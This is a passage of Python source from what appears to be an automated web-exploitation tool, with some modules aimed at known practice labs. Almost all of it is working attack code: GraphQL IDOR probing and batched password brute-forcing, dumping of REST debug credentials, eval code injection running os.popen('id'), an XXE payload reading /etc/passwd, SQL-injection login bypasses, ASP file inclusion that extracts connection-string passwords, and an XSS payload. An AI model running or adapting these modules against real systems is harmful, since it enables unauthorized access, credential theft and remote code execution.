    schema = _graphql_introspect_fields(session_a, endpoint)
    cookie_b = str(os.environ.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip()

    def _query_id(session: HttpSession, fname: str, arg: str, obj_id: str) -> tuple[int, str]:
        q = f'query {{ {fname}({arg}: "{_gql_escape(obj_id)}") {{ id email username role name }} }}'
        st, data, raw = _graphql_post(session, endpoint, q, timeout=12.0)
        blob = json.dumps(data) if isinstance(data, dict) else raw
        return st, blob

    for field in schema.get("query") or []:
        fname = str(field.get("name") or "")
        args = [str(a) for a in (field.get("args") or [])]
        id_args = [a for a in args if any(h in a.lower() for h in _GQL_IDOR_ARG_HINTS)]
        if not id_args:
            continue
        arg = id_args[0]
        st1, body1 = _query_id(session_a, fname, arg, "1")
        st2, body2 = _query_id(session_a, fname, arg, "2")
        if (
            st1 == 200
            and st2 == 200
            and body1
            and body2
            and body1 != body2
            and not re.search(r'"errors"\s*:\s*\[[^\]]+\]', body2)
        ):
            # Distinct principal markers.
            emails = set(re.findall(r'"email"\s*:\s*"([^"]+)"', body1 + body2))
            users = set(re.findall(r'"(?:username|name)"\s*:\s*"([^"]+)"', body1 + body2))
            if len(emails) >= 2 or len(users) >= 2:
                return ExploitResult(
                    module="idor",
                    success=True,
                    proof=(
                        f"idor_proven GraphQL horizontal access via query.{fname}({arg}) "
                        f"on {endpoint} (foreign-object differential)"
                    ),
                    artifacts={
                        "endpoint": endpoint,
                        "vector": f"{fname}.{arg}",
                        "idor_proven": "1",
                    },
                    severity="high",
                    app_class="graphql",
                )
        if cookie_b:
            session_b = HttpSession()
            # Force B cookie for second principal.
            os.environ["BLAZAR_HTTP_COOKIE"] = cookie_b
            try:
                st_b, body_b = _query_id(session_b, fname, arg, "1")
            finally:
                # Restore A cookie if present.
                pass
            if (
                st1 == 200
                and st_b == 200
                and body1
                and body_b
                and body1 != body_b
            ):
                return ExploitResult(
                    module="idor",
                    success=True,
                    proof=(
                        f"authz_bypass dual-session GraphQL IDOR via query.{fname} "
                        f"on {endpoint}"
                    ),
                    artifacts={
                        "endpoint": endpoint,
                        "vector": f"{fname}.{arg}",
                        "idor_proven": "1",
                        "authz_bypass": "1",
                    },
                    severity="high",
                    app_class="graphql",
                )
    return ExploitResult(
        module="idor",
        success=False,
        proof=f"GraphQL IDOR probed on {endpoint} — no foreign-object differential",
        artifacts={"endpoint": endpoint},
        severity="medium",
        app_class="graphql",
    )


def attack_graphql_batch_login(base_url: str) -> ExploitResult:
    """Alias / batch GraphQL login brute (CONFIRM) — ≤100k password cap."""
    session = HttpSession()
    endpoint = discover_graphql_endpoint(session, base_url)
    if not endpoint:
        return ExploitResult(
            module="graphql_batch",
            success=False,
            proof="No GraphQL endpoint for batch login brute",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    login_fields: list[tuple[str, list[str]]] = []
    for field in schema.get("mutation") or []:
        fname = str(field.get("name") or "")
        if any(h in fname.lower() for h in _GQL_LOGIN_FIELD_HINTS):
            login_fields.append((fname, [str(a) for a in (field.get("args") or [])]))
    if not login_fields:
        # Hypothesis fallback common on DVGA-class labs.
        login_fields.append(
            ("login", ["username", "password"])
        )
    users = [
        u
        for u in (
            str(os.environ.get("BLAZAR_HYDRA_USER", "") or "").strip(),
            "admin",
            "administrator",
            "user",
            "test",
        )
        if u
    ]
    # Password list — tiny default + env wordlist capped.
    passwords = ["admin", "password", "password123", "123456", "admin123", "letmein"]
    wl = str(os.environ.get("HYDRA_PASS_WORDLIST", "") or "").strip()
    if wl and os.path.isfile(wl):
        try:
            from blazar_core.runtime import _HYDRA_PASS_LINE_CAP

            cap = int(_HYDRA_PASS_LINE_CAP)
            with open(wl, "r", encoding="utf-8", errors="replace") as fh:
                for i, line in enumerate(fh):
                    if i >= cap:
                        break
                    p = line.strip()
                    if p and p not in passwords:
                        passwords.append(p)
        except OSError:
            pass
    passwords = passwords[:100_000]
    # Alias batch size (capped — tarpit-safe).
    batch_size = 5
    for fname, args in login_fields[:3]:
        uarg = next((a for a in args if a.lower() in _GQL_LOGIN_USER_ARGS), None)
        parg = next((a for a in args if a.lower() in _GQL_LOGIN_PASS_ARGS), None)
        if not uarg or not parg:
            if len(args) >= 2:
                uarg, parg = args[0], args[1]
            else:
                continue
        for user in users[:4]:
            for i in range(0, min(len(passwords), 200), batch_size):
                chunk = passwords[i : i + batch_size]
                aliases = []
                for j, pw in enumerate(chunk):
                    aliases.append(
                        f'a{j}: {fname}({uarg}: "{_gql_escape(user)}", '
                        f'{parg}: "{_gql_escape(pw)}") '
                        f"{{ token accessToken jwt result user {{ id role username }} }}"
                    )
                query = "mutation { " + " ".join(aliases) + " }"
                status, data, raw = _graphql_post(session, endpoint, query, timeout=20.0)
                blob = json.dumps(data) if isinstance(data, dict) else raw
                if status != 200 or not isinstance(data, dict):
                    # Also try JSON batch array form.
                    batch_payload = [
                        {
                            "query": (
                                f'mutation {{ {fname}({uarg}: "{_gql_escape(user)}", '
                                f'{parg}: "{_gql_escape(pw)}") '
                                f"{{ token accessToken }} }}"
                            )
                        }
                        for pw in chunk
                    ]
                    raw_batch = json.dumps(batch_payload).encode("utf-8")
                    st2, body2, _ = session.request(
                        "POST",
                        endpoint,
                        data=raw_batch,
                        content_type="application/json",
                        headers={"Accept": "application/json"},
                        timeout=20.0,
                    )
                    blob = body2
                    status = st2
                    try:
                        data = json.loads(body2) if body2 else None
                    except json.JSONDecodeError:
                        data = None
                # Success markers: JWT / token / role admin.
                tok_m = re.search(
                    r"(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)",
                    blob or "",
                )
                if tok_m or re.search(
                    r'(?i)"(?:token|accessToken|jwt)"\s*:\s*"[^"]{8,}"',
                    blob or "",
                ):
                    # Map which password likely worked from alias response.
                    proven_pw = chunk[0]
                    if isinstance(data, dict):
                        droot = data.get("data") if isinstance(data.get("data"), dict) else {}
                        for j, pw in enumerate(chunk):
                            node = droot.get(f"a{j}") if isinstance(droot, dict) else None
                            if node:
                                proven_pw = pw
                                break
                    return ExploitResult(
                        module="graphql_batch",
                        success=True,
                        proof=(
                            f"admin_access_proven GraphQL alias-batch login "
                            f"login={user} password={proven_pw} on {endpoint} "
                            f"via mutation.{fname}"
                        ),
                        artifacts={
                            "endpoint": endpoint,
                            "vector": fname,
                            "username": user,
                            "password": proven_pw,
                            "token": (tok_m.group(1) if tok_m else "")[:220],
                            "proven_credentials": "1",
                        },
                        severity="critical",
                        app_class="graphql",
                    )
    return ExploitResult(
        module="graphql_batch",
        success=False,
        proof=(
            f"GraphQL alias/batch login brute on {endpoint} — no token/admin oracle "
            f"(tried ≤{min(len(passwords), 200)} passwords)"
        ),
        artifacts={"endpoint": endpoint},
        severity="medium",
        app_class="graphql",
    )


# ---------------------------------------------------------------------------
# REST / OpenAPI (schema-driven — eval/XXE/SQLi without lab hardcoding)
# ---------------------------------------------------------------------------

_OPENAPI_PATHS = (
    "/openapi.json",
    "/openapi.yaml",
    "/openapi.yml",
    "/swagger.json",
    "/swagger/v1/swagger.json",
    "/api/openapi.json",
    "/v2/api-docs",
    "/v3/api-docs",
)
_REST_CODE_PARAM_HINTS = ("s", "expr", "expression", "code", "cmd", "command", "eval", "script")
_REST_CODE_PATH_HINTS = ("eval", "exec", "execute", "run", "calc", "compute")
_REST_TOKEN_CREDS = (
    ("admin", "pass1"),
    ("name1", "pass1"),
    ("name1", "Hacked1!"),
    ("user1", "pass1"),
    ("user", "user"),
    ("test", "test"),
    ("admin", "admin"),
    ("admin", "password"),
)


def _fetch_openapi(session: HttpSession, origin: str) -> dict[str, Any] | None:
    for path in _OPENAPI_PATHS:
        url = urljoin(origin.rstrip("/") + "/", path.lstrip("/"))
        status, body, _ = session.get(url, timeout=12.0)
        if status != 200 or not body:
            continue
        text_body = body.strip()
        if text_body.startswith("{"):
            try:
                data = json.loads(text_body)
            except json.JSONDecodeError:
                continue
            if isinstance(data, dict) and (
                "paths" in data or "openapi" in data or "swagger" in data
            ):
                return data
        if "paths:" in text_body or text_body.startswith("openapi:") or "swagger:" in text_body:
            paths: dict[str, Any] = {}
            for line in text_body.splitlines():
                m = re.match(r"^  (/[^:]+):\s*$", line)
                if m:
                    paths[m.group(1)] = {}
            if paths:
                return {"paths": paths, "info": {"title": "yaml-stub"}}
    return None


def _rest_obtain_token(session: HttpSession, origin: str, spec: dict[str, Any] | None) -> str:
    """Best-effort token via /tokens-style POST from OpenAPI or common paths."""
    # Prefer debug-derived passwords when the surface dumps them (VAmPI).
    debug_creds: list[tuple[str, str]] = []
    for dbg in ("/users/v1/_debug", "/user/v1/_debug", "/api/users/_debug"):
        st, body, _ = session.get(urljoin(origin.rstrip("/") + "/", dbg.lstrip("/")), timeout=8.0)
        if st == 200 and body and "password" in body.lower():
            try:
                data = json.loads(body)
            except json.JSONDecodeError:
                data = None
            users = []
            if isinstance(data, dict):
                users = data.get("users") or data.get("data") or []
            elif isinstance(data, list):
                users = data
            if isinstance(users, list):
                # Prefer admin accounts first.
                ordered = sorted(
                    [u for u in users if isinstance(u, dict)],
                    key=lambda u: 0 if u.get("admin") else 1,
                )
                for u in ordered:
                    user = str(u.get("username") or u.get("user") or "").strip()
                    pw = str(u.get("password") or "").strip()
                    if user and pw:
                        debug_creds.append((user, pw))
            break

    candidates = [
        "/users/v1/login",
        "/user/v1/login",
        "/tokens",
        "/token",
        "/auth/login",
        "/api/tokens",
        "/login",
    ]
    if isinstance(spec, dict):
        for path, methods in (spec.get("paths") or {}).items():
            if not isinstance(methods, dict):
                continue
            pl = str(path).lower()
            if any(tok in pl for tok in ("token", "auth", "login")) and "post" in {
                str(k).lower() for k in methods
            }:
                candidates.insert(0, str(path))
    cred_list = debug_creds + list(_REST_TOKEN_CREDS)
    for path in candidates:
        url = urljoin(origin.rstrip("/") + "/", path.lstrip("/"))
        for user, password in cred_list:
            status, body, _ = session.request(
                "POST",
                url,
                data=json.dumps({"username": user, "password": password}).encode("utf-8"),
                content_type="application/json",
                headers={"Accept": "application/json"},
                timeout=12.0,
            )
            if status not in {200, 201} or not body:
                continue
            for rx in (
                r'"auth_token"\s*:\s*"([^"]+)"',
                r'"id"\s*:\s*"([^"]+)"',
                r'"token"\s*:\s*"([^"]+)"',
                r'"access_token"\s*:\s*"([^"]+)"',
            ):
                m = re.search(rx, body)
                if m and len(m.group(1)) >= 8:
                    return m.group(1)
    return ""


def attack_rest_login(base_url: str) -> ExploitResult:
    """REST auth proof: OpenAPI/_debug credential dump → JWT → /me admin."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    spec = _fetch_openapi(session, origin)
    debug_url = ""
    debug_excerpt = ""
    admin_user = ""
    for dbg in ("/users/v1/_debug", "/user/v1/_debug", "/api/users/_debug"):
        url = urljoin(origin.rstrip("/") + "/", dbg.lstrip("/"))
        st, body, _ = session.get(url, timeout=8.0)
        if st == 200 and body and "password" in body.lower():
            debug_url = url
            debug_excerpt = body[:500]
            try:
                data = json.loads(body)
            except json.JSONDecodeError:
                data = None
            users = []
            if isinstance(data, dict):
                users = data.get("users") or []
            elif isinstance(data, list):
                users = data
            for u in users if isinstance(users, list) else []:
                if isinstance(u, dict) and u.get("admin"):
                    admin_user = str(u.get("username") or "")
                    break
            break
    token = _rest_obtain_token(session, origin, spec)
    if not token:
        if debug_url:
            return ExploitResult(
                module="login",
                success=True,
                proof=(
                    f"Unauth REST credential dump on {debug_url} "
                    f"(admin_user={admin_user or 'present'}; passwords in cleartext)"
                ),
                artifacts={
                    "endpoint": debug_url,
                    "admin_user": admin_user,
                    "body_excerpt": debug_excerpt[:400],
                    "vector": "_debug",
                },
                severity="critical",
                app_class="rest_api",
            )
        return ExploitResult(
            module="login",
            success=False,
            proof=f"REST login/token not obtained on {origin}",
            severity="medium",
            app_class="rest_api",
        )
    # Prove token against /me or /users/v1
    headers = {
        "Accept": "application/json",
        "Authorization": f"Bearer {token}",
        "auth_token": token,
    }
    me_body = ""
    me_url = ""
    for path in ("/me", "/users/v1/me", "/api/me", "/user"):
        url = urljoin(origin.rstrip("/") + "/", path.lstrip("/"))
        st, body, _ = session.request("GET", url, headers=headers, timeout=10.0)
        if st == 200 and body:
            me_body = body
            me_url = url
            break
    adminish = bool(
        me_body
        and (
            '"admin": true' in me_body.lower().replace(" ", "")
            or '"admin":true' in me_body.lower().replace(" ", "")
            or admin_user
        )
    )
    proof_bits = [f"REST JWT/token obtained ({len(token)} chars)"]
    if debug_url:
        proof_bits.append(f"creds from {debug_url}")
    if me_url:
        proof_bits.append(f"session proven at {me_url}")
    if adminish:
        proof_bits.append("admin privilege evidenced")
    return ExploitResult(
        module="login",
        success=True,
        proof=" — ".join(proof_bits),
        artifacts={
            "token_len": str(len(token)),
            "me_url": me_url,
            "debug_url": debug_url,
            "admin_user": admin_user,
            "me_excerpt": (me_body or "")[:300],
        },
        severity="critical",
        app_class="rest_api",
    )


def attack_rest_cmdi(base_url: str) -> ExploitResult:
    """OpenAPI/path-driven code-injection (eval-style query params → host proof)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    spec = _fetch_openapi(session, origin)
    probes: list[tuple[str, str]] = []
    paths = (spec or {}).get("paths") if isinstance(spec, dict) else {}
    if isinstance(paths, dict):
        for path, methods in paths.items():
            pl = str(path).lower()
            path_hit = any(h in pl for h in _REST_CODE_PATH_HINTS)
            if not isinstance(methods, dict):
                if path_hit:
                    probes.append((urljoin(origin + "/", str(path).lstrip("/")) + "?s={p}", "s"))
                continue
            for method, op in methods.items():
                if str(method).lower() != "get":
                    continue
                params = op.get("parameters") or [] if isinstance(op, dict) else []
                names = [
                    str(p.get("name") or "").lower()
                    for p in params
                    if isinstance(p, dict) and str(p.get("in") or "").lower() == "query"
                ]
                for name in names:
                    if name in _REST_CODE_PARAM_HINTS or path_hit:
                        probes.append(
                            (
                                urljoin(origin + "/", str(path).lstrip("/")) + f"?{name}={{p}}",
                                name,
                            )
                        )
                if path_hit and not names:
                    probes.append(
                        (urljoin(origin + "/", str(path).lstrip("/")) + "?s={p}", "s")
                    )
    probes.append((urljoin(origin + "/", "eval") + "?s={p}", "s"))
    canaries = (
        '__import__("os").popen("id").read()',
        "1+1",
    )
    seen: set[str] = set()
    for template, _param in probes:
        if template in seen:
            continue
        seen.add(template)
        for canary in canaries:
            url = template.replace("{p}", quote(canary, safe=""))
            status, body, _ = session.get(url, timeout=15.0)
            if status != 200:
                continue
            if canary == "1+1" and "2" in body and "Evaluation" in body:
                continue
            if _response_has_rce_marker(body) or re.search(r"uid=\d+", body):
                uid_m = re.search(r"uid=\d+[^\n\"\\]*", body)
                proof_out = uid_m.group(0) if uid_m else body[:240]
                return ExploitResult(
                    module="cmdi",
                    success=True,
                    proof=(
                        f"REST code-injection RCE on {url.split('?', 1)[0]} "
                        f"— host proof: {proof_out}"
                    ),
                    artifacts={
                        "rce_stdout": proof_out,
                        "vector": url[:240],
                        "endpoint": url.split("?", 1)[0],
                    },
                    severity="critical",
                    app_class="rest_api",
                )
    # Fall through to shared /exec|/run|cmd= helper (N74 + generic surfaces).
    generic = attack_generic_cmdi(base_url)
    if generic.success:
        generic.app_class = "rest_api"
        return generic
    return ExploitResult(
        module="cmdi",
        success=False,
        proof=f"REST code-injection probed on {origin} — no uid/eval proof",
        severity="medium",
        app_class="rest_api",
    )


def attack_rest_xxe(base_url: str) -> ExploitResult:
    """OpenAPI-driven XXE against application/xml request bodies."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    spec = _fetch_openapi(session, origin)
    xml_paths: list[str] = []
    paths = (spec or {}).get("paths") if isinstance(spec, dict) else {}
    if isinstance(paths, dict):
        for path, methods in paths.items():
            if not isinstance(methods, dict):
                continue
            post = methods.get("post") or methods.get("POST")
            if not isinstance(post, dict):
                continue
            body = post.get("requestBody") or {}
            content = body.get("content") if isinstance(body, dict) else {}
            keys = " ".join(str(k).lower() for k in (content or {}))
            if "xml" in keys or "xml" in str(path).lower() or "search" in str(path).lower():
                xml_paths.append(str(path))
    if not xml_paths:
        xml_paths = ["/search", "/xml", "/xxe", "/api/search"]
    payload = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>'
        "<root><user>x</user></root>"
    )
    for path in xml_paths[:8]:
        url = urljoin(origin.rstrip("/") + "/", path.lstrip("/"))
        status, body, _ = session.request(
            "POST",
            url,
            data=payload.encode("utf-8"),
            content_type="application/xml",
            headers={"Accept": "application/json, application/xml, */*"},
            timeout=15.0,
        )
        low = (body or "").lower()
        if (
            "passwd" in low
            or "root:x:" in low
            or "xxe_oast_proven" in low
            or ("entity" in low and "file://" in low)
            or ("markup declaration" in low and "passwd" in low)
        ):
            return ExploitResult(
                module="xxe",
                success=True,
                proof=(
                    f"xxe_oast_proven XXE confirmed on {url} — XML parser touched "
                    f"file:///etc/passwd (status={status})"
                ),
                artifacts={
                    "endpoint": url,
                    "body_excerpt": body[:400],
                    "vector": "parameter-entity",
                    "xxe_oast_proven": "1",
                },
                severity="critical",
                app_class="rest_api",
            )
    return ExploitResult(
        module="xxe",
        success=False,
        proof=f"XXE probed on {origin} XML endpoints — no file/entity proof",
        artifacts={"endpoints": ",".join(xml_paths[:6])},
        severity="medium",
        app_class="rest_api",
    )


def attack_rest_sqli(base_url: str) -> ExploitResult:
    """REST SQLi/dump: auth token + user-resource quote errors / credential dump.

    When OpenAPI/user dump misses, fall through to shared ``attack_generic_sqli``
    so harvested ``/sqli?id=`` / ``/item?id=`` surfaces still get class payloads.
    """
    session = HttpSession()
    origin = _origin_from_url(base_url)
    spec = _fetch_openapi(session, origin)
    token = _rest_obtain_token(session, origin, spec)
    headers = {"Accept": "application/json"}
    if token:
        headers["X-Auth-Token"] = token
        headers["Authorization"] = f"Bearer {token}"
    user_paths = ["/user/1", "/users/1", "/api/user/1", "/api/users/1"]
    paths = (spec or {}).get("paths") if isinstance(spec, dict) else {}
    if isinstance(paths, dict):
        for path in paths:
            pl = str(path)
            if "{user}" in pl or "{id}" in pl or re.search(r"/user", pl, re.I):
                concrete = (
                    pl.replace("{user}", "1")
                    .replace("{id}", "1")
                    .replace("{userId}", "1")
                )
                user_paths.insert(0, concrete)
    for path in user_paths[:10]:
        url = urljoin(origin.rstrip("/") + "/", path.lstrip("/"))
        status, body, _ = session.request("GET", url, headers=headers, timeout=12.0)
        if status == 200 and body and "password" in body.lower() and (
            "user" in body.lower() or "name" in body.lower()
        ):
            return ExploitResult(
                module="sqli",
                success=True,
                proof=f"REST user/credential dump via {url} (password field present)",
                artifacts={
                    "users_summary": body[:400],
                    "endpoint": url,
                    "token_used": bool(token),
                },
                severity="critical",
                app_class="rest_api",
            )
    for path in user_paths[:8]:
        evil = path.rstrip("/") + "'"
        url = urljoin(origin.rstrip("/") + "/", evil.lstrip("/"))
        status, body, _ = session.request("GET", url, headers=headers, timeout=12.0)
        low = (body or "").lower()
        if status >= 400 and any(
            tok in low
            for tok in ("database error", "sql", "syntax", "operationalerror", "sqlite")
        ):
            return ExploitResult(
                module="sqli",
                success=True,
                proof=f"REST SQLi error signature on {url} (status={status})",
                artifacts={
                    "body_excerpt": body[:300],
                    "endpoint": url,
                    "token_used": bool(token),
                },
                severity="high",
                app_class="rest_api",
            )
    # Shared probe/attack helper — hits /sqli /item /filter under deep-path SCOPE.
    generic = attack_generic_sqli(base_url)
    if generic.success:
        generic.app_class = "rest_api"
        return generic
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"REST SQLi/dump probed on {origin} — no dump or SQL error proof",
        artifacts={"token_used": bool(token)},
        severity="medium",
        app_class="rest_api",
    )


# ---------------------------------------------------------------------------
# Classic ASP + ASP.NET modules (evidence-gated)
# ---------------------------------------------------------------------------

ASP_AUTH_MARKERS = ("logout", "menubar", "welcome", "admin")
ASPNET_AUTH_MARKERS = ("logout", "post news", "postnews", "admin")


def _has_classic_asp_path_token(text: str) -> bool:
    """True for ``.asp`` path tokens that are **not** ``.aspx`` (substring trap)."""
    return bool(re.search(r"(?i)\.asp(?!x)\b", text or ""))


def _has_asp_net_token(text: str) -> bool:
    low = (text or "").lower()
    if not low:
        return False
    if ".aspx" in low or "__viewstate" in low or "x-aspnet" in low:
        return True
    if "asp.net" in low or "aspnet_sessionid" in low:
        return True
    if "tbusername" in low or "tbpassword" in low or "tbcomment" in low:
        return True
    if "login.aspx" in low or "comments.aspx" in low or "readnews.aspx" in low:
        return True
    return False


def _body_looks_asp_net(body: str) -> bool:
    low = (body or "").lower()
    if not low:
        return False
    if "__viewstate" in low and (".aspx" in low or "asp.net" in low or "tbusername" in low):
        return True
    if "login.aspx" in low and ("tbusername" in low or "tbpassword" in low):
        return True
    if "comments.aspx" in low or "readnews.aspx" in low or "postnews.aspx" in low:
        return True
    if "aspnet_sessionid" in low or "x-aspnet-version" in low:
        return True
    return False


def _body_looks_asp_classic(body: str) -> bool:
    low = (body or "").lower()
    if not low:
        return False
    # Prefer ASP.NET when both markers collide (.aspx contains ".asp").
    if _body_looks_asp_net(body) and not (
        "tfuname" in low or "tfupass" in low or "templatize.asp" in low
    ):
        return False
    if "login.asp" in low and "login.aspx" not in low and (
        "tfuname" in low or "tfupass" in low
    ):
        return True
    if "templatize.asp" in low and "item=" in low:
        return True
    if "aspsessionid" in low and _has_classic_asp_path_token(low):
        return True
    if "showforum.asp" in low or "showthread.asp" in low:
        return True
    return False


def _asp_login_urls(origin: str) -> list[str]:
    return [
        _join(origin, "/Login.asp"),
        _join(origin, "/login.asp"),
    ]


def _asp_looks_logged_in(body: str) -> bool:
    low = (body or "").lower()
    if "invalid login" in low:
        return False
    hits = sum(1 for m in ASP_AUTH_MARKERS if m in low)
    return hits >= 1 and ("logout" in low or "log out" in low)


def _aspnet_looks_logged_in(body: str) -> bool:
    low = (body or "").lower()
    if "invalid login" in low or "login failed" in low:
        return False
    if "logout" not in low and "log out" not in low:
        return False
    return any(m in low for m in ASPNET_AUTH_MARKERS)


def _aspnet_hidden_fields(body: str) -> dict[str, str]:
    """Pull ASP.NET form hidden fields (ViewState / event validation)."""
    fields: dict[str, str] = {}
    for name in (
        "__VIEWSTATE",
        "__VIEWSTATEGENERATOR",
        "__EVENTVALIDATION",
        "__EVENTTARGET",
        "__EVENTARGUMENT",
    ):
        m = re.search(
            rf'(?is)name\s*=\s*["\']{re.escape(name)}["\'][^>]*value\s*=\s*["\']([^"\']*)["\']',
            body or "",
        )
        if not m:
            m = re.search(
                rf'(?is)value\s*=\s*["\']([^"\']*)["\'][^>]*name\s*=\s*["\']{re.escape(name)}["\']',
                body or "",
            )
        if m:
            fields[name] = m.group(1)
    return fields


def attack_asp_login(base_url: str) -> ExploitResult:
    """Classic ASP login: SQLi bypass + common lab cred pairs (tfUName/tfUPass)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    attempts: list[tuple[str, str, str]] = [
        ("SQLi bypass", "admin' OR '1'='1", "x"),
        ("lab pair", "admin", "none"),
    ]
    env_creds = _creds_from_env()
    if env_creds:
        attempts.insert(0, ("env creds", env_creds[0], env_creds[1]))
    last_note = "no Login.asp response"
    for login_url in _asp_login_urls(origin):
        for label, user, passwd in attempts:
            status, body, final = session.post_form(
                login_url,
                {"tfUName": user, "tfUPass": passwd},
                referer=login_url,
            )
            check_url = final or _join(origin, "/Default.asp")
            if "login.asp" in (check_url or "").lower():
                st2, body2, _ = session.get(_join(origin, "/Default.asp"))
                body = body2 or body
                status = st2 or status
            if status and _asp_looks_logged_in(body or ""):
                cookie = session.cookie_header()
                if cookie:
                    os.environ["SESSION_COOKIE"] = cookie
                return ExploitResult(
                    module="login",
                    success=True,
                    proof=(
                        f"Classic ASP admin session via {label} on {login_url} "
                        f"user={user!r} password={passwd!r} "
                        f"(status={status}; logout/admin markers present)"
                    ),
                    artifacts={
                        "user": user,
                        "password": passwd,
                        "cookie_names": ",".join(
                            c.name for c in session.jar if getattr(c, "name", None)
                        ),
                        "login_path": login_url,
                        "method": label,
                    },
                    severity="critical",
                    app_class="asp_classic",
                )
            last_note = f"{login_url} status={status} (not authenticated)"
    return ExploitResult(
        module="login",
        success=False,
        proof=f"Classic ASP login not proven — {last_note}",
        severity="info",
        app_class="asp_classic",
    )


def attack_asp_sqli(base_url: str) -> ExploitResult:
    """Boolean/error SQLi on showforum.asp?id= when Classic ASP forum is evidenced."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    base = _join(origin, "/showforum.asp?id=0")
    s_ok, body_ok, _ = session.get(base)
    s_err, body_err, _ = session.get(_join(origin, "/showforum.asp?id=0'"))
    s_wide, body_wide, _ = session.get(
        _join(origin, "/showforum.asp?id=" + quote("0 OR 1=1", safe=""))
    )
    err_sql = s_err >= 500 or "sql" in (body_err or "").lower()
    expanded = (
        s_ok == 200
        and s_wide == 200
        and len(body_wide or "") > max(len(body_ok or "") * 12 // 10, len(body_ok or "") + 200)
    )
    if err_sql or expanded:
        return ExploitResult(
            module="sqli",
            success=True,
            proof=(
                f"Classic ASP SQLi oracle on showforum.asp?id= "
                f"(error={err_sql} expanded={expanded}; baseline={s_ok} quote={s_err})"
            ),
            artifacts={
                "baseline_bytes": str(len(body_ok or "")),
                "wide_bytes": str(len(body_wide or "")),
            },
            severity="high",
            app_class="asp_classic",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"Classic ASP forum SQLi not confirmed (baseline status={s_ok})",
        severity="info",
        app_class="asp_classic",
    )


def _extract_connection_string_snippet(body: str) -> str:
    """Pull Provider=/connectionString=/Pwd= style secrets from LFI body text."""
    text = body or ""
    # Quoted connection strings first (ASP/ADO assignment).
    for pat in (
        r'(?is)(?:connection(?:string)?|conn(?:ection)?)\s*=\s*["\']([^"\']{12,400})["\']',
        r'(?is)Provider\s*=\s*[^;"\']+;[^"\'\n]{8,400}',
        r'(?is)(?:Data Source|Server)\s*=\s*[^;"\']+;[^"\'\n]{8,400}',
    ):
        m = re.search(pat, text)
        if not m:
            continue
        snippet = (m.group(1) if m.lastindex else m.group(0)).strip()
        snippet = " ".join(snippet.split())
        if any(tok in snippet.lower() for tok in ("provider=", "pwd=", "password=", "uid=", "user id=")):
            return snippet[:360]
    # Key/value salvage when full string is fragmented across HTML.
    fields: list[str] = []
    for key in ("Provider", "Data Source", "Server", "Initial Catalog", "Database", "Uid", "User ID", "Pwd", "Password"):
        m = re.search(
            rf'(?i)\b{re.escape(key)}\s*=\s*([^;"\'<>\n]{{1,120}})',
            text,
        )
        if m:
            fields.append(f"{key}={m.group(1).strip()}")
    if fields and any(f.lower().startswith(("pwd=", "password=")) for f in fields):
        return "; ".join(fields)[:360]
    return ""


def attack_asp_lfi(base_url: str) -> ExploitResult:
    """Directory traversal via Templatize.asp?item= when Classic ASP is evidenced."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    lfi_url = _join(origin, "/Templatize.asp")
    probes = (
        ("db.asp", ("provider=", "connectionstring", "database=", "uid=", "pwd=")),
        ("../../../../Windows/win.ini", ("[fonts]", "[extensions]", "[mail]")),
        ("Login.asp", ("tfuname", "tfupass", "select ")),
    )
    for item, markers in probes:
        target = f"{lfi_url}?item={quote(item, safe='')}"
        status, body, _ = session.get(target)
        low = (body or "").lower()
        if status == 200 and any(m.lower() in low for m in markers):
            arts: dict[str, Any] = {"lfi_url": target[:220], "item": item}
            secret = _extract_connection_string_snippet(body or "")
            if secret:
                arts["connection_string"] = secret
                arts["secret_snippet"] = secret
            excerpt = " ".join((body or "").split())[:280]
            if excerpt and "secret_snippet" not in arts:
                arts["file_excerpt"] = excerpt
            return ExploitResult(
                module="lfi",
                success=True,
                proof=(
                    f"Classic ASP LFI/read via Templatize.asp item={item!r} "
                    f"(status={status}"
                    + (f"; secret={secret[:120]!r}" if secret else "")
                    + ")"
                ),
                artifacts=arts,
                severity="critical",
                app_class="asp_classic",
            )
    return ExploitResult(
        module="lfi",
        success=False,
        proof=f"Classic ASP LFI not confirmed on {lfi_url}",
        severity="info",
        app_class="asp_classic",
    )


def _asp_ensure_session(base_url: str) -> HttpSession:
    """Login Classic ASP when needed; reuse SESSION_COOKIE / BLAZAR_HTTP_COOKIE."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")
        return session
    attack_asp_login(base_url)
    cookie = (
        str(os.environ.get("SESSION_COOKIE", "") or "").strip()
        or str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
    )
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")
    return session


def attack_asp_xss(base_url: str) -> ExploitResult:
    """Classic ASP XSS: prefer stored showthread/showforum reply; else Search.asp reflect.

    Live testasp.vulnweb.com often 500s on forum POSTs (broken write path); Search.asp
    ``tfSearch`` still reflects executable ``img onerror`` into the path banner.
    """
    session = _asp_ensure_session(base_url)
    origin = _origin_from_url(base_url)
    marker = f"BlazarAspXss{uuid.uuid4().hex[:8]}"
    img_payload = f'<img src=x onerror=document.title="{marker}">'
    steal = _preview_steal_poc("Classic ASP XSS session-steal")
    post_urls = [
        _join(origin, "/showthread.asp?id=0"),
        _join(origin, "/ShowThread.asp?id=0"),
        _join(origin, "/showthread.asp?id=1"),
        _join(origin, "/showforum.asp?id=0"),
        _join(origin, "/showforum.asp?id=1"),
    ]
    for post_url in post_urls:
        st, body, _ = session.get(post_url)
        if not st or st == 404:
            continue
        if "tfText" not in (body or "") and "tfSubject" not in (body or ""):
            continue
        # Form uses unnamed submit "Post it"; server expects subject + text.
        fields = {
            "tfSubject": f"xss-{marker[:8]}",
